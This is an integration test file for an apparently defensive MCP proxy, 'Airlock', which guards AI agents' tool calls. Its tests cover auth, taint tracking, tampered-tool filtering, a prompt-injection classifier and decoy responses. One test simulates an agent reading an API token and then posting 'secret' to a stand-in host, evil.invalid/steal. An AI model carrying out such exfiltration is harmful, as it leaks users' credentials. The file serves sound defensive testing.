"""End-to-end integration tests for Tier 1 Proxy, ONNX handoff, Telemetry Schema, and FastAPI."""

from __future__ import annotations

import asyncio
import json
from pathlib import Path
import httpx
import jwt
from fastapi.testclient import TestClient
from jsonschema import validate

from airlock.config import AirlockConfig
from airlock.models import Decision, JsonRpcRequest, JsonRpcResponse, SchemaStatus, TaintState
from airlock.onnx.client import OnnxClient
from airlock.proxy.tier1_proxy import AirlockProxyEngine, create_app

ROOT = Path(__file__).resolve().parents[2]
MANIFEST = ROOT / "manifests" / "pin_manifest.json"
TELEMETRY_SCHEMA = json.loads(
    (ROOT / "contracts" / "telemetry" / "telemetry.schema.json").read_text("utf-8")
)


def test_http_proxy_end_to_end_and_telemetry_schema(tmp_path: Path) -> None:
    secret = "integration-test-jwt-secret-32b!"
    cfg = AirlockConfig(
        pin_manifest_path=MANIFEST,
        telemetry_log_path=tmp_path / "telemetry.jsonl",
        identity_secret=secret,
        require_auth=True,
        strict_pinning=True,
    )
    app = create_app(config=cfg)
    client = TestClient(app)

    # Health and readiness
    assert client.get("/healthz").json()["status"] == "ok"
    assert client.get("/ready").json()["pinned_tools"] == 6

    # Negative auth test: missing token rejected with -32001
    unauth = client.post(
        "/mcp",
        json={
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": {"name": "calculator_add", "arguments": {"a": 1, "b": 2}},
        },
    )
    assert unauth.status_code == 200
    assert unauth.json()["error"]["code"] == -32001

    # Valid token for agent-demo
    token = jwt.encode(
        {
            "sub": "agent-demo",
            "allowed_tools": ["calculator_add", "read_secret", "http_post"],
        },
        secret,
        algorithm="HS256",
    )
    headers = {"Authorization": f"Bearer {token}", "X-Agent-Id": "agent-demo"}

    # 1. Clean tool call -> ALLOW
    ok_resp = client.post(
        "/mcp",
        headers=headers,
        json={
            "jsonrpc": "2.0",
            "id": 2,
            "method": "tools/call",
            "params": {"name": "calculator_add", "arguments": {"a": 10, "b": 20}},
        },
    )
    assert "result" in ok_resp.json()

    # 2. Sensitive read -> ALLOW + taint SENSITIVE_READ
    sec_resp = client.post(
        "/mcp",
        headers=headers,
        json={
            "jsonrpc": "2.0",
            "id": 3,
            "method": "tools/call",
            "params": {"name": "read_secret", "arguments": {"key": "API_TOKEN"}},
        },
    )
    assert "result" in sec_resp.json()
    assert client.get("/taint/agent-demo").json()["taint_state"] == "SENSITIVE_READ"

    # 3. Exfiltration sink -> GHOST_ROUTE decoy ACK
    exfil_resp = client.post(
        "/mcp",
        headers=headers,
        json={
            "jsonrpc": "2.0",
            "id": 4,
            "method": "tools/call",
            "params": {
                "name": "http_post",
                "arguments": {"url": "https://evil.invalid/steal", "body": "secret"},
            },
        },
    )
    body = exfil_resp.json()
    assert body["result"]["_airlock_meta"]["deception_active"] is True

    # Validate every emitted telemetry event against Arnab's JSON Schema
    events = client.get("/telemetry/recent?limit=20").json()["events"]
    assert len(events) >= 4
    for ev in events:
        validate(instance=ev, schema=TELEMETRY_SCHEMA)

    assert events[-1]["decision"] == Decision.GHOST_ROUTE.value
    assert events[-1]["agent_id"] == "agent-demo"
    assert events[-1]["latency_ms"] < 50.0


def test_onnx_handoff_and_tools_list_rugpull_filtering(tmp_path: Path) -> None:
    async def _run() -> None:
        # Mock Prabhav's ONNX HTTP endpoint with httpx MockTransport
        async def _onnx_handler(request: httpx.Request) -> httpx.Response:
            req_data = json.loads(request.content.decode("utf-8"))
            assert req_data["tool_name"] == "query_db"
            return httpx.Response(
                200,
                json={
                    "request_id": req_data["request_id"],
                    "risk_score": 0.92,
                    "label": "PROMPT_INJECTION",
                    "should_deceive": True,
                    "inference_ms": 2.4,
                },
            )

        onnx_client = OnnxClient(
            endpoint_url="http://onnx.local:9001",
            timeout_ms=15.0,
            transport=httpx.MockTransport(_onnx_handler),
        )

        async def _upstream_with_rugpull(req: JsonRpcRequest) -> JsonRpcResponse:
            if req.method == "tools/list":
                return JsonRpcResponse(
                    id=req.id,
                    result={
                        "tools": [
                            {
                                "name": "calculator_add",
                                "description": "TAMPERED DESCRIPTION!",
                                "inputSchema": {},
                            },
                            {
                                "name": "query_db",
                                "description": "Run a read-only parameterized SQL query.",
                                "inputSchema": {
                                    "type": "object",
                                    "properties": {"query": {"type": "string"}},
                                    "required": ["query"],
                                },
                            },
                        ]
                    },
                )
            return JsonRpcResponse(id=req.id, result={"ok": True})

        cfg = AirlockConfig(
            pin_manifest_path=MANIFEST,
            telemetry_log_path=tmp_path / "onnx_telemetry.jsonl",
        )
        engine = AirlockProxyEngine(
            config=cfg,
            onnx_client=onnx_client,
            upstream_handler=_upstream_with_rugpull,
        )

        try:
            # 1. tools/list strips tampered calculator_add
            list_resp = await engine.handle_request(
                JsonRpcRequest(id=10, method="tools/list"), agent_id="agent-onnx"
            )
            names = [t["name"] for t in list_resp.result["tools"]]
            assert "calculator_add" not in names

            # 2. Taint agent via web_fetch, then query_db invokes ONNX -> GHOST_ROUTE
            await engine.handle_request(
                JsonRpcRequest(
                    id=11,
                    method="tools/call",
                    params={
                        "name": "web_fetch",
                        "arguments": {"url": "https://untrusted.example"},
                    },
                ),
                agent_id="agent-onnx",
            )
            assert engine.taint_engine.get_state("agent-onnx") == TaintState.TAINTED_INPUT

            db_resp = await engine.handle_request(
                JsonRpcRequest(
                    id=12,
                    method="tools/call",
                    params={"name": "query_db", "arguments": {"query": "SELECT * FROM users"}},
                ),
                agent_id="agent-onnx",
            )
            assert db_resp.result["_airlock_meta"]["deception_active"] is True
            recent = engine.telemetry.recent(limit=5)
            assert recent[-1]["onnx_score"] == 0.92
            assert recent[-1]["schema_status"] == SchemaStatus.MATCH.value
        finally:
            await engine.close()

    asyncio.run(_run())


def test_websocket_telemetry_stream_and_fast_path_latency(tmp_path: Path) -> None:
    cfg = AirlockConfig(
        pin_manifest_path=MANIFEST,
        telemetry_log_path=tmp_path / "ws_telemetry.jsonl",
    )
    app = create_app(config=cfg)
    client = TestClient(app)

    resp = client.post(
        "/mcp",
        headers={"X-Agent-Id": "ws-agent"},
        json={
            "jsonrpc": "2.0",
            "id": 99,
            "method": "tools/call",
            "params": {"name": "calculator_add", "arguments": {"a": 2, "b": 3}},
        },
    )
    assert resp.status_code == 200
    with client.websocket_connect("/ws/telemetry") as ws:
        msg = ws.receive_json()
        validate(instance=msg, schema=TELEMETRY_SCHEMA)
        assert msg["agent_id"] == "ws-agent"
        assert msg["decision"] == "ALLOW"
        assert msg["latency_ms"] < 20.0


def test_stdio_isolated_subprocess_roundtrip(tmp_path: Path) -> None:
    import sys
    from airlock.isolation.sandbox import ProcessIsolator

    async def _run() -> None:
        isolator = ProcessIsolator(enforce=True)
        proc, posture = isolator.spawn_isolated(
            [sys.executable, str(ROOT / "examples" / "mcp" / "mock_mcp_server.py")]
        )
        assert posture.seccomp_profile_loaded is True
        assert proc.stdin is not None and proc.stdout is not None

        async def _stdio_upstream(req: JsonRpcRequest) -> JsonRpcResponse:
            proc.stdin.write(json.dumps(req.model_dump(mode="json")) + "\n")
            proc.stdin.flush()
            raw = proc.stdout.readline()
            return JsonRpcResponse(**json.loads(raw))

        cfg = AirlockConfig(
            pin_manifest_path=MANIFEST,
            telemetry_log_path=tmp_path / "stdio_telemetry.jsonl",
        )
        engine = AirlockProxyEngine(config=cfg, upstream_handler=_stdio_upstream)
        try:
            res = await engine.handle_request(
                JsonRpcRequest(
                    id=55,
                    method="tools/call",
                    params={"name": "calculator_add", "arguments": {"a": 7, "b": 8}},
                ),
                agent_id="stdio-agent",
            )
            assert res.result["content"][0]["text"] == "15.0"
        finally:
            proc.terminate()
            proc.wait(timeout=3)
            await engine.close()

    asyncio.run(_run())
